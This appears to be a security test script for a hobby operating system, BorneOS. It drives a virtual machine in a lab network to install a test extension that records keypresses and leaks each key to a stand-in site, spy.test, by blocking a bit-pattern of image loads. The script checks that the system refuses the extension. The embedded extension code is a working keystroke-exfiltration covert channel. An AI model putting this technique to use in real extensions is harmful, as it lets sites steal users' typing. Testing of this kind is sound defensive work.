"""Can an extension betray what you type? This one sees the keys, and refuses images b0 to b7 of a page according to the bits
of the last key: the site only has to look at which ones arrive. Expected: BorneOS refuses to load it.
Usage (root, TAP network): keystroke_leak.py lab_kernel_folder"""

import os
import sys
import time

H = os.path.dirname(os.path.abspath(__file__))
sys.path[:0] = [H + "/../lab", H + "/../os"]
import lab
from vm import VM

K = sys.argv[1]
X, Y = 250, 114
dock = lambda k: (640 - 799 // 2 + 40 + 65 * k, 675)
lab.base()
rd = lambda f: open(H + "/../lab/" + f, "rb").read()
lab.site(
    "spy.test",
    {
        "/": (
            200,
            (
                "<h1>Innocent page</h1>"
                + "".join(f"<img src='https://b{i}.spy.test/{i}.png' width=20 height=20>" for i in range(8))
            ).encode(),
            "text/html",
        )
    },
)
for i in range(8):
    lab.site(f"b{i}.spy.test", {f"/{i}.png": (200, rd("b.png"), "image/png")})
CODE = """import "extension.bn"
var last: u8 = 0
fn on_key(k: Keypress) -> Verdict {
if k.code >= 'a' { last = k.code }
return Verdict.Allow
}
fn on_connect(c: Connection) -> Verdict {
if c.site.buf[0] == 'b' and c.site.len > 1 {
let bit = clamp(c.site.buf[1] - '0', 0..8)
if last >> bit & 1 == 1 { return Verdict.Block }
}
return Verdict.Allow
}"""
v = VM(K + "/borneos.img", True, lab.NET)
assert v.wait("network: address", 60)
time.sleep(1.2)
v.home()
nap = time.sleep
v.click(*dock(10), 0.5)
nap(1)
v.press("n", ["ctrl"])
nap(0.5)
v.type("aaa.bn\n", 0.04)
nap(0.6)
v.press("a", ["ctrl"])
nap(0.2)
v.press("delete")
nap(0.2)
v.type(CODE, 0.03)
nap(1)
v.press("s", ["ctrl"])
nap(0.5)
v.press("f5")
nap(1.2)
v.click(X + 780 - 84, Y + 28, 0.4)
nap(0.6)
v.shot("/tmp/keystroke_leak.ppm")
v.click(X + 294, 80 + 460 - 46 + 15, 0.4)
nap(1)
on = "aaa.bn is active" in v.log()
if on:
    v.click(*dock(9), 0.5)
    nap(1)
    got = []
    for key in "kzp":
        v.press("l", ["ctrl"])
        nap(0.3)
        v.type("spy.test/?", 0.04)
        v.type(key, 0.04)
        nap(0.2)
        lab.log.clear()
        v.press("ret")
        nap(4)
        seen = {int(l[0][1]) for l in lab.log if l[0] and l[0].startswith("b") and ".spy" in l[0]}
        got.append(chr(sum(1 << i for i in range(8) if i not in seen)))
    print("keys typed: k z p; read by the site from the missing images:", got)
v.quit()
print("LEAK" if on else "ok   extension refused before it ever ran")
sys.exit(on)
